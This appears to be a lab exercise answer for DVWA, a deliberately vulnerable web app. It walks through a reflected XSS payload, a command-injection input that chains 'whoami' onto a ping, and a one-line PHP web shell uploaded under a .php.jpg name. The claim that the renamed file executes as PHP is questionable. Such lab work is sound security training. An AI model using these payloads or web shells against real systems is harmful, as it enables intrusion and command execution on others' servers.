# SET 4 - Q6: DVWA — XSS, Command Injection, File Upload

DVWA is a deliberately vulnerable web app. Set **DVWA Security = Low**.
Perform only on your own authorised DVWA instance.

## A) XSS (Reflected) — Vulnerabilities → XSS (Reflected)
```html
<script>alert('XSS Test')</script>
```
A JavaScript alert box displaying "XSS Test" pops up.

## B) Command Injection — Vulnerabilities → Command Injection
```
127.0.0.1; whoami
```
The ping output is shown, followed by the username (the `;` runs a second command).

## C) File Upload — Vulnerabilities → File Upload
Create `shell.php` with:
```php
<?php system($_GET['cmd']); ?>
```
Rename to `shell.php.jpg` and upload, then open:
```
http://localhost/dvwa/hackable/uploads/shell.php.jpg?cmd=whoami
```
The web server executes the command and returns the username.
